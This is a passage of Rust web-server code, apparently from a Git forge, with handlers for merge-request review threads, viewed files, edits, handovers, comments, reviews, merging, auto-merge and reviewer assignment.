        _ => ("waiting", "Not reviewed yet".to_owned()),
    }
}

/// The rows of a change's list of versions: author, age, and patch size
/// from Git, comments on each version's own diff, its checks, and how the
/// ledger bound it.
async fn version_rows(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: &MergeRequest,
    change: &ChangeInfo,
    ledger: &[&slath_db::mr_ledger::Entry],
) -> Result<Vec<VersionRow>, AppError> {
    let stats = state.services.mr_version_stats(m, &change.versions).await?;
    let idents: Vec<slath_service::git_identities::CommitIdent<'_>> = stats
        .iter()
        .map(|s| slath_service::git_identities::CommitIdent {
            oid: s.oid.as_str(),
            author_email: &s.author_email,
            committer_email: "",
        })
        .collect();
    let people = state
        .services
        .commit_people(subject, a.repo.id, &idents)
        .await?;
    let mut stats: Vec<Option<VersionStat>> = stats
        .iter()
        .zip(people)
        .map(|(s, p)| {
            Some(VersionStat {
                author: s.author_name.clone(),
                author_account: p.author,
                time: time(s.author_time),
                files: s.files,
                added: s.added,
                removed: s.removed,
            })
        })
        .collect();
    stats.resize_with(change.versions.len(), || None);
    let threads = state.services.mr_threads(subject, a, m).await?;
    let oids: Vec<String> = change
        .versions
        .iter()
        .map(|v| v.commit_oid.clone())
        .collect();
    let statuses = state.services.statuses_of_commits(m.repo_id, &oids).await?;
    Ok(change
        .versions
        .iter()
        .zip(stats)
        .map(|(v, stat)| VersionRow {
            stat,
            comments: threads
                .iter()
                .filter(|t| t.thread.anchor.new_oid.as_deref() == Some(v.commit_oid.as_str()))
                .map(|t| t.comments.iter().filter(|c| c.deleted_at.is_none()).count())
                .sum(),
            checks: statuses.get(&v.commit_oid).and_then(|s| checks_summary(s)),
            matched: ledger
                .iter()
                .rev()
                .find(|e| {
                    e.kind == "binding"
                        && e.revision_seq == Some(v.revision)
                        && e.detail.get("commit").and_then(serde_json::Value::as_str)
                            == Some(v.commit_oid.as_str())
                })
                .map_or_else(|| "recorded".to_owned(), |e| binding_text(e))
                .chars()
                .enumerate()
                .map(|(i, c)| if i == 0 { c.to_ascii_uppercase() } else { c })
                .collect(),
            v: v.clone(),
        })
        .collect())
}

#[derive(Template)]
#[template(path = "repo/merge_request_interdiff.html")]
struct InterdiffPage {
    ctx: PageCtx,
    header: RepoHeader,
    h: MrHeading,
    from: i32,
    to: i32,
    text: String,
    too_big: bool,
}

#[derive(Deserialize)]
struct InterdiffQuery {
    from: i32,
    to: Option<i32>,
}

async fn interdiff(
    State(state): State<AppState>,
    ctx: PageCtx,
    session: MaybeSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Query(q): Query<InterdiffQuery>,
) -> Result<Response, AppError> {
    let subject = session.subject();
    let (a, m) = state.services.mr(&subject, &ns, &repo, number(&n)?).await?;
    let to = q.to.unwrap_or(m.revisions);
    let (out, too_big) = state
        .services
        .mr_revision_interdiff(&m, q.from, to)
        .await?
        .ok_or_else(AppError::not_found)?;
    Ok(render(&InterdiffPage {
        header: RepoHeader::load(&state, &a, &subject, TAB).await,
        h: heading(&state, &subject, &a, m).await?,
        from: q.from,
        to,
        text: slath_markup::reveal_hidden(&String::from_utf8_lossy(&out)).into_owned(),
        too_big,
        ctx,
    }))
}

/// Adds review features to a merge request diff: threads under their
/// lines, the comment form, and viewed files (collapsed while unchanged).
/// `commit`: a change's own diff, whose threads are those made on it.
async fn attach_review(
    state: &AppState,
    subject: &Subject,
    a: &RepoAccess,
    m: &MergeRequest,
    diff: &mut DiffView,
    dq: &DiffQuery,
    commit: Option<&str>,
) -> Result<(), AppError> {
    use slath_service::mr_threads::Position;
    if matches!(subject, Subject::Anonymous) {
        return Ok(());
    }
    let rc = RefContext {
        ns: a.repo.namespace.clone(),
        repo: a.repo.name.clone(),
    };
    let mut threads: std::collections::HashMap<
        (String, String, String),
        Vec<super::diff::InlineThread>,
    > = std::collections::HashMap::new();
    for t in state.services.mr_threads(subject, a, m).await? {
        let key = match (&t.position, commit) {
            (
                Position::Current {
                    path,
                    side,
                    line_end,
                    ..
                },
                None,
            ) => (path.clone(), side.clone(), line_end.to_string()),
            (_, Some(c)) if t.thread.anchor.new_oid.as_deref() == Some(c) => {
                let an = &t.thread.anchor;
                match (&an.path, &an.side, an.line_end) {
                    (Some(p), Some(sd), Some(e)) => (p.clone(), sd.clone(), e.to_string()),
                    _ => continue,
                }
            }
            _ => continue,
        };
        let mut comments = Vec::new();
        for (i, c) in t.comments.iter().enumerate() {
            let author = Who::account(c.author.clone());
            if i == 0 && t.thread.finding.is_some() {
                // A finding's message is plain text.
                comments.push((
                    author,
                    MarkupHtml::from_markup(String::new()),
                    false,
                    Some(c.body.clone()),
                ));
                continue;
            }
            let html = state
                .services
                .render_markdown(subject, Some(&rc), &c.body)
                .await?;
            comments.push((author, MarkupHtml::from_markup(html), c.pending, None));
        }
        threads
            .entry(key)
            .or_default()
            .push(super::diff::InlineThread {
                link: mr_url(
                    &a.repo.namespace,
                    &a.repo.name,
                    m.number,
                    &format!("#thread-{}", t.thread.id),
                ),
                id: t.thread.id.to_string(),
                finding: t.thread.finding.as_deref().map(finding_label),
                resolved: t.thread.resolved_at.is_some(),
                addressed_by: t
                    .thread
                    .addressed_at
                    .and(t.thread.addressed_by.clone())
                    .filter(|_| t.thread.resolved_at.is_none()),
                from: match t.position {
                    Position::Current { from, .. } => from,
                    _ => None,
                },
                comments,
            });
    }
    let viewed = state.services.viewed_files(subject, m).await?;
    let hunks = state.services.viewed_hunks(subject, m).await?;
    for f in &mut diff.files {
        let file_mark = viewed.contains(&f.path);
        let seen = |k: &String| file_mark || hunks.contains(&(f.path.clone(), k.clone()));
        for h in &mut f.hunks {
            h.viewed = seen(&h.key);
        }
        // Viewed as a file: marked at its blob, or every hunk viewed.
        if file_mark || (!f.hunk_keys.is_empty() && f.hunk_keys.iter().all(seen)) {
            f.viewed = true;
            if dq.file != Some(f.index) {
                f.load = "click";
                f.hunks.clear();
            }
        }
    }
    diff.mark_review(&threads);
    let base = mr_url(&a.repo.namespace, &a.repo.name, m.number, "");
    diff.review = Some(super::diff::ReviewCtx {
        thread_post: format!("{base}/threads"),
        viewed_post: format!("{base}/viewed"),
        back: diff.href.clone(),
        can_comment: a.can(subject, Action::MrComment),
        threads,
        composer: dq.composer(),
        commit: commit.map(str::to_owned),
        revision: m.revisions,
    });
    Ok(())
}

#[derive(Deserialize)]
struct ThreadForm {
    #[serde(default)]
    body: String,
    #[serde(default)]
    path: String,
    #[serde(default)]
    side: String,
    #[serde(default)]
    line_start: String,
    #[serde(default)]
    line_end: String,
    #[serde(default)]
    revision: String,
    commit: Option<String>,
    #[serde(default)]
    mode: String,
    #[serde(default)]
    back: String,
    /// A brief edit's ID and an item's index, for a thread on a brief.
    brief: Option<String>,
    brief_item: Option<String>,
}

async fn new_thread(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<ThreadForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let start: Option<i32> = f.line_start.trim().parse().ok();
    let input = slath_service::mr_threads::NewThread {
        body: f.body,
        path: Some(f.path).filter(|p| !p.is_empty()),
        side: Some(f.side).filter(|p| !p.is_empty()),
        line_start: start,
        line_end: f.line_end.trim().parse().ok().or(start),
        revision: f.revision.trim().parse().ok(),
        commit: f.commit.filter(|c| !c.is_empty()),
        pending: f.mode == "pending",
        brief: f
            .brief
            .as_deref()
            .and_then(|b| b.parse().ok())
            .zip(f.brief_item.as_deref().and_then(|x| x.parse().ok())),
    };
    match state
        .services
        .create_thread(&s.subject, (&ns, &repo, n), &input)
        .await
    {
        Ok(t) => Ok(Redirect::to(&back_to(
            &ns,
            &repo,
            n,
            &f.back,
            &format!("#thread-{}", t.thread.id),
        ))
        .into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

/// Marks a file or one hunk viewed or not: `path`, `viewed`, `back`, and
/// `hunk` (one hunk's key) or `hunks` (the file's hunk keys, repeated).
async fn set_viewed(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    body: axum::body::Bytes,
) -> Result<Response, AppError> {
    use slath_service::mr_threads::Viewed;
    let n = number(&n)?;
    let pairs = crate::auth::form_pairs(&body);
    let get = |k: &str| {
        pairs
            .iter()
            .find(|(p, _)| p == k)
            .map(|(_, v)| v.clone())
            .unwrap_or_default()
    };
    let viewed = get("viewed") == "true";
    let hunk = get("hunk");
    let hunks: Vec<String> = pairs
        .iter()
        .filter(|(p, _)| p == "hunks")
        .map(|(_, v)| v.clone())
        .collect();
    let mark = if hunk.is_empty() {
        Viewed::File {
            viewed,
            hunks: &hunks,
        }
    } else {
        Viewed::Hunk { key: &hunk, viewed }
    };
    state
        .services
        .set_viewed(&s.subject, (&ns, &repo, n), &get("path"), mark)
        .await?;
    // Back to the hunk: `#diff-<file>-h<hunk>` only.
    let anchor = Some(get("anchor")).filter(|a| {
        a.strip_prefix("#diff-").is_some_and(|r| {
            !r.is_empty() && r.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-')
        })
    });
    Ok(Redirect::to(&back_to(
        &ns,
        &repo,
        n,
        &get("back"),
        anchor.as_deref().unwrap_or_default(),
    ))
    .into_response())
}

/// `/{ns}/{repo}/issues/{n}` of a merge request leads here.
pub(super) async fn issue_redirect(
    state: &AppState,
    subject: &Subject,
    ns: &str,
    repo: &str,
    n: i32,
) -> Option<Response> {
    state
        .services
        .mr(subject, ns, repo, n)
        .await
        .ok()
        .map(|_| Redirect::to(&mr_url(ns, repo, n, "")).into_response())
}

// ---------------------------------------------------------------- actions

#[derive(Template)]
#[template(path = "repo/issue_edit.html")]
struct EditPage {
    ctx: PageCtx,
    header: RepoHeader,
    /// The path line's levels: (link, name).
    levels: Vec<(String, String)>,
    heading: String,
    action: String,
    back: String,
    title: Option<String>,
    body: String,
    errors: Vec<FieldError>,
}

/// The path line of a merge request's edit pages: Merge requests, then
/// the merge request.
fn edit_levels(ns: &str, repo: &str, n: i32) -> Vec<(String, String)> {
    vec![
        (
            format!("/{ns}/{repo}/merge-requests"),
            "Merge requests".to_owned(),
        ),
        (mr_url(ns, repo, n, ""), format!("!{n}")),
    ]
}

impl EditPage {
    fn error(&self, field: &str) -> Option<&str> {
        error_for(&self.errors, field)
    }
}

/// The edit form calls the description `body`.
fn body_errors(errors: Vec<FieldError>) -> Vec<FieldError> {
    errors
        .into_iter()
        .map(|mut e| {
            if e.field == "description" {
                e.field = "body".into();
            }
            e
        })
        .collect()
}

#[derive(Deserialize)]
struct EditForm {
    #[serde(default)]
    title: String,
    #[serde(default)]
    body: String,
}

async fn edit_page(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let (a, m) = state
        .services
        .mr(&s.subject, &ns, &repo, number(&n)?)
        .await?;
    if !state.services.mr_perms(&s.subject, &a, &m).edit {
        return Err(AppError::forbidden());
    }
    Ok(render(&EditPage {
        header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
        levels: edit_levels(&ns, &repo, m.number),
        heading: format!("Edit merge request !{}", m.number),
        action: mr_url(&ns, &repo, m.number, "/edit"),
        back: mr_url(&ns, &repo, m.number, ""),
        title: Some(m.title),
        body: m.description,
        errors: Vec::new(),
        ctx,
    }))
}

async fn edit(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<EditForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .edit_mr(&s.subject, &ns, &repo, n, &f.title, &f.body)
        .await
    {
        Ok(()) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=saved")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            let (a, _) = state.services.mr(&s.subject, &ns, &repo, n).await?;
            let mut res = render(&EditPage {
                header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
                levels: edit_levels(&ns, &repo, n),
                heading: format!("Edit merge request !{n}"),
                action: mr_url(&ns, &repo, n, "/edit"),
                back: mr_url(&ns, &repo, n, ""),
                title: Some(f.title),
                body: f.body,
                errors: body_errors(errors),
                ctx,
            });
            *res.status_mut() = StatusCode::UNPROCESSABLE_ENTITY;
            Ok(res)
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Template)]
#[template(path = "repo/mr_handover.html")]
struct HandoverPage {
    ctx: PageCtx,
    header: RepoHeader,
    number: i32,
    action: String,
    back: String,
    to: String,
    errors: Vec<FieldError>,
}

impl HandoverPage {
    fn error(&self, field: &str) -> Option<&str> {
        error_for(&self.errors, field)
    }
}

async fn handover_page(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let (a, m) = state
        .services
        .mr(&s.subject, &ns, &repo, number(&n)?)
        .await?;
    let (_, hand_over) = accountable_side(&state, &s.subject, &a, &m).await?;
    if !hand_over {
        return Err(AppError::forbidden());
    }
    Ok(render(&HandoverPage {
        header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
        number: m.number,
        action: mr_url(&ns, &repo, m.number, "/accountable"),
        back: mr_url(&ns, &repo, m.number, ""),
        to: String::new(),
        errors: Vec::new(),
        ctx,
    }))
}

#[derive(Deserialize)]
struct AccountableForm {
    step: String,
    #[serde(default)]
    to: String,
}

/// Takes responsibility, offers a handover, or answers one.
async fn accountable_step(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<AccountableForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let (r, done) = match f.step.as_str() {
        "take" => (
            state
                .services
                .take_responsibility(&s.subject, &ns, &repo, n)
                .await,
            "taken",
        ),
        "handover" => (
            state
                .services
                .hand_over(&s.subject, &ns, &repo, n, &f.to)
                .await,
            "offered",
        ),
        "accept" | "decline" | "withdraw" => (
            state
                .services
                .answer_handover(&s.subject, &ns, &repo, n, &f.step)
                .await,
            match f.step.as_str() {
                "accept" => "accepted",
                "decline" => "declined",
                _ => "withdrawn",
            },
        ),
        _ => return Err(AppError::not_found()),
    };
    match r {
        Ok(()) => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, &format!("?status={done}"))).into_response())
        }
        Err(ServiceError::Invalid(errors)) if f.step == "handover" => {
            let (a, _) = state.services.mr(&s.subject, &ns, &repo, n).await?;
            let mut res = render(&HandoverPage {
                header: RepoHeader::load(&state, &a, &s.subject, TAB).await,
                number: n,
                action: mr_url(&ns, &repo, n, "/accountable"),
                back: mr_url(&ns, &repo, n, ""),
                to: f.to,
                errors,
                ctx,
            });
            *res.status_mut() = StatusCode::UNPROCESSABLE_ENTITY;
            Ok(res)
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct StateForm {
    #[serde(default)]
    state: String,
    /// Why a member closes it.
    #[serde(default)]
    reason: String,
}

async fn set_state(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<StateForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let services = &state.services;
    let changed = match CloseReason::parse(&f.reason) {
        Ok(why) if f.state == "closed" => {
            services
                .close_mr_because(&s.subject, &ns, &repo, n, why)
                .await
        }
        _ => {
            services
                .set_mr_open(&s.subject, &ns, &repo, n, f.state == "open")
                .await
        }
    };
    match changed {
        Ok(()) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct AcceptForm {
    /// Its author's next ones don't wait either.
    #[serde(default)]
    trust: String,
}

/// `POST …/merge-requests/{n}/accept`: takes it out of triage.
async fn accept(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<AcceptForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let services = &state.services;
    services
        .accept_mr(&s.subject, &ns, &repo, n, !f.trust.is_empty())
        .await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response())
}

#[derive(Deserialize)]
struct DraftForm {
    #[serde(default)]
    draft: String,
}

async fn set_draft(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<DraftForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    state
        .services
        .set_mr_draft(&s.subject, &ns, &repo, n, f.draft == "true")
        .await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response())
}

#[derive(Deserialize)]
struct EditsForm {
    #[serde(default)]
    allow: String,
}

async fn set_maintainer_edits(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<EditsForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    state
        .services
        .set_maintainer_edits(&s.subject, &ns, &repo, n, f.allow == "true")
        .await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response())
}

async fn publish_source(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    state
        .services
        .publish_source(&s.subject, &ns, &repo, n)
        .await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response())
}

async fn restore(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .restore_mr_branch(&s.subject, &ns, &repo, n)
        .await
    {
        Ok(()) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=restored")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct CommentForm {
    #[serde(default)]
    body: String,
    /// "Comment and close" (`closed`) or "Comment and reopen" (`open`).
    #[serde(default)]
    state: Option<String>,
    /// The composer's button: `comment` (or none), or a review's verdict
    /// (`approve`, `request_changes`, `defer`, `accountable_review`).
    #[serde(default)]
    verdict: String,
    /// "Who decides", for `defer`.
    #[serde(default)]
    defer_to: String,
}

/// The composer below a merge request's conversation: a comment, or a
/// review when its button names a verdict or pending line comments wait
/// to be sent along.
async fn comment(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<CommentForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let change = f
        .state
        .as_deref()
        .filter(|s| matches!(*s, "closed" | "open"));
    let sent = ReviewForm {
        verdict: if f.verdict.is_empty() {
            "comment".to_owned()
        } else {
            f.verdict.clone()
        },
        body: f.body.clone(),
        defer_to: f.defer_to.clone(),
    };
    let failed = |errors| {
        mr_page_showing(
            &state,
            ctx.clone(),
            &s.subject,
            (&ns, &repo, n),
            None,
            (errors, Some(&sent)),
            ("all", false, None),
        )
    };
    if change.is_none() {
        if sent.verdict != "comment" {
            return review(&state, ctx, &s.subject, (&ns, &repo, n), &sent).await;
        }
        // A name under "Who decides" belongs to "Approve, let them
        // decide": a plain comment would drop it without a word.
        if !sent.defer_to.trim().is_empty() {
            return failed(vec![FieldError {
                field: "defer_to".into(),
                code: "invalid".into(),
                message: "To leave the decision to them, choose Approve, let them decide; or clear this field.".into(),
            }])
            .await;
        }
        // Pending line comments go along with a review's comment, as
        // they did with the review form.
        let (_, m) = state.services.mr(&s.subject, &ns, &repo, n).await?;
        if state.services.pending_comments(&s.subject, &m).await? > 0 {
            return review(&state, ctx, &s.subject, (&ns, &repo, n), &sent).await;
        }
    }
    let added = if change.is_some() && f.body.trim().is_empty() {
        Ok(None)
    } else {
        state
            .services
            .add_mr_comment(&s.subject, &ns, &repo, n, &f.body)
            .await
            .map(Some)
    };
    let added = match (added, change) {
        (Ok(c), Some(to)) => state
            .services
            .set_mr_open(&s.subject, &ns, &repo, n, to == "open")
            .await
            .map(|()| c),
        (r, None) => r,
        (Err(e), Some(_)) => Err(e),
    };
    match added {
        Ok(Some(c)) => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, &format!("#comment-{}", c.id))).into_response())
        }
        Ok(None) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "")).into_response()),
        Err(ServiceError::Invalid(errors)) => failed(errors).await,
        Err(e) => Err(e.into()),
    }
}

/// The composer's fields as sent, for a review and for showing them again
/// after a failed submit.
struct ReviewForm {
    verdict: String,
    body: String,
    defer_to: String,
}

/// Submits the composer as a review of the current revision.
async fn review(
    state: &AppState,
    ctx: PageCtx,
    subject: &Subject,
    (ns, repo, n): (&str, &str, i32),
    f: &ReviewForm,
) -> Result<Response, AppError> {
    // "Approve, let them decide" is an approval naming who decides; the
    // other verdicts ignore that field.
    let defer = f.verdict == "defer";
    let result = if defer && f.defer_to.trim().is_empty() {
        Err(ServiceError::invalid(
            "defer_to",
            "required",
            "Name a user or a team who decides.",
        ))
    } else {
        state
            .services
            .submit_review(
                subject,
                (ns, repo, n),
                if defer { "approve" } else { &f.verdict },
                &f.body,
                (None, defer.then_some(f.defer_to.as_str())),
            )
            .await
    };
    match result {
        Ok(r) => {
            Ok(Redirect::to(&mr_url(ns, repo, n, &format!("#review-{}", r.id))).into_response())
        }
        Err(ServiceError::Invalid(errors)) => {
            mr_page_showing(
                state,
                ctx,
                subject,
                (ns, repo, n),
                None,
                (errors, Some(f)),
                ("all", false, None),
            )
            .await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
pub(super) struct MergeFormInput {
    #[serde(default)]
    strategy: String,
    #[serde(default)]
    expected_head_oid: String,
    #[serde(default)]
    commit_message: String,
    delete_source: Option<String>,
    /// "Land up to here" on a change's page.
    #[serde(default)]
    upto_change: String,
}

impl From<MergeFormInput> for slath_service::merge::MergeInput {
    fn from(f: MergeFormInput) -> Self {
        Self {
            strategy: Some(f.strategy).filter(|x| !x.is_empty()),
            expected_head_oid: f.expected_head_oid,
            commit_message: Some(f.commit_message).filter(|x| !x.trim().is_empty()),
            delete_source: Some(f.delete_source.is_some()),
            upto_change: Some(f.upto_change).filter(|x| !x.is_empty()),
        }
    }
}

async fn merge(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<MergeFormInput>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .merge_mr(&s.subject, (&ns, &repo, n), &f.into())
        .await
    {
        Ok(m) if m.state == "open" => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, "/changes?status=landed")).into_response())
        }
        Ok(_) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=merged")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(ServiceError::Conflict(slath_service::Conflict { detail: why, .. })) => {
            let errors = vec![FieldError {
                field: "merge".into(),
                code: "conflict".into(),
                message: why,
            }];
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

/// "Check out" on a fork merge request: its branch `mr/<n>` shows in the
/// viewer's fetches from now on.
async fn note_checkout(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let (_, m) = state.services.mr(&s.subject, &ns, &repo, n).await?;
    state.services.note_checkout(&s.subject, &m).await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=checkout")).into_response())
}

/// Applies the chosen suggestions (`comments`, or just `only` when a
/// suggestion's own button was used) in the chosen mode.
async fn apply_suggestions(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    body: axum::body::Bytes,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    let pairs = crate::auth::form_pairs(&body);
    let get = |k: &str| pairs.iter().find(|(p, _)| p == k).map(|(_, v)| v.clone());
    let picked: Vec<String> = match get("only") {
        Some(one) => vec![one],
        None => pairs
            .iter()
            .filter(|(p, _)| p == "comments")
            .map(|(_, v)| v.clone())
            .collect(),
    };
    let ids: Vec<uuid::Uuid> = picked.iter().filter_map(|c| c.parse().ok()).collect();
    let mode = slath_service::suggestions::ApplyMode::parse(&get("mode").unwrap_or_default())?;
    let head = get("expected_head_oid");
    match state
        .services
        .apply_suggestions(&s.subject, (&ns, &repo, n), &ids, mode, head.as_deref())
        .await
    {
        Ok(_) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=applied")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            let errors = errors
                .into_iter()
                .map(|e| FieldError {
                    field: "suggestions".into(),
                    ..e
                })
                .collect();
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(ServiceError::Conflict(slath_service::Conflict { detail: why, .. })) => {
            let errors = vec![FieldError {
                field: "suggestions".into(),
                code: "conflict".into(),
                message: why,
            }];
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct AutoMergeForm {
    #[serde(default)]
    strategy: String,
    #[serde(default)]
    expected_head_oid: String,
}

async fn set_auto_merge(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<AutoMergeForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .set_auto_merge(
            &s.subject,
            (&ns, &repo, n),
            Some(f.strategy.as_str()),
            &f.expected_head_oid,
        )
        .await
    {
        Ok(m) if m.state == "merged" => {
            Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=merged")).into_response())
        }
        Ok(_) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=auto_merge")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(ServiceError::Conflict(slath_service::Conflict { detail: why, .. })) => {
            let errors = vec![FieldError {
                field: "merge".into(),
                code: "conflict".into(),
                message: why,
            }];
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

async fn cancel_auto_merge(
    State(state): State<AppState>,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    state
        .services
        .cancel_auto_merge(&s.subject, (&ns, &repo, n))
        .await?;
    Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=auto_merge_cancelled")).into_response())
}

#[derive(Deserialize)]
struct UpdateBranchForm {
    #[serde(default)]
    method: String,
    #[serde(default)]
    expected_head_oid: String,
}

async fn update_branch(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<UpdateBranchForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .update_mr_branch(
            &s.subject,
            (&ns, &repo, n),
            &f.method,
            Some(f.expected_head_oid.as_str()),
        )
        .await
    {
        Ok(_) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=updated")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(ServiceError::Conflict(slath_service::Conflict { detail: why, .. })) => {
            let errors = vec![FieldError {
                field: "update".into(),
                code: "conflict".into(),
                message: why,
            }];
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct ReviewersForm {
    #[serde(default)]
    reviewers: String,
}

async fn set_reviewers(
    State(state): State<AppState>,
    ctx: PageCtx,
    RequireSession(s): RequireSession,
    Path((ns, repo, n)): Path<(String, String, String)>,
    Form(f): Form<ReviewersForm>,
) -> Result<Response, AppError> {
    let n = number(&n)?;
    match state
        .services
        .set_mr_reviewers(&s.subject, (&ns, &repo, n), &names(&f.reviewers))
        .await
    {
        Ok(()) => Ok(Redirect::to(&mr_url(&ns, &repo, n, "?status=reviewers")).into_response()),
        Err(ServiceError::Invalid(errors)) => {
            mr_page(&state, ctx, &s.subject, (&ns, &repo, n), None, errors).await
        }
        Err(e) => Err(e.into()),
    }
}

#[derive(Deserialize)]
struct ReplyForm {
    #[serde(default)]
    body: String,
    /// `pending` adds it to the review instead of sending it now.
    #[serde(default)]
    mode: String,
    /// The reply box's Resolve thread checkbox.
    #[serde(default)]
    resolve: Option<String>,
    /// Where to go afterwards (a page of this merge request).
    #[serde(default)]
    back: String,
}

/// `back` if it's a page of this merge request, else its conversation.
fn back_to(ns: &str, repo: &str, n: i32, back: &str, anchor: &str) -> String {
    let base = mr_url(ns, repo, n, "");
    let target = if back.starts_with(&base) && !back.contains("//") && !back.contains('#') {
        back.to_owned()
    } else {
        base
    };
    format!("{target}{anchor}")
}

async fn thread_reply(
    State(state): State<AppState>,
